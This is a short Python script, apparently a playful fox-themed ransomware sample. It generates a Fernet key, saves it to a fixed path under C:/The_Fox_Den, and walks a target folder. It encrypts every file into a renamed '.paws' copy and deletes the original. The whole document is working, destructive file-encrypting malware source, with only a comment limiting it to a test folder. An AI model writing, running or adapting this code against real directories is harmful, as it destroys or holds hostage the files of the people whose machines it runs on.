import os, cryptography
from cryptography.fernet import Fernet

def get_key():
    key_path = "C:/The_Fox_Den/Golden_Paw.key"
    if not os.path.exists(key_path):
        os.makedirs("C:/The_Fox_Den", exist_ok=True)
        key = Fernet.generate_key()
        with open(key_path, "wb") as f: f.write(key)
    with open(key_path, "rb") as f: return f.read()

def furrify(target_dir):
    cipher = Fernet(get_key())
    for root, _, files in os.walk(target_dir):
        for file in files:
            if file.endswith(".paws"): continue
            path = os.path.join(root, file)
            with open(path, "rb") as f: data = f.read()
            
            # Encrypt and rename
            enc_data = cipher.encrypt(data)
            owo_name = file.replace("r", "w").replace("l", "w") + ".paws"
            with open(os.path.join(root, owo_name), "wb") as f: f.write(enc_data)
            os.remove(path)

if __name__ == "__main__":
    # Test on a specific 'Target' folder only!
    furrify("./Target_Folder")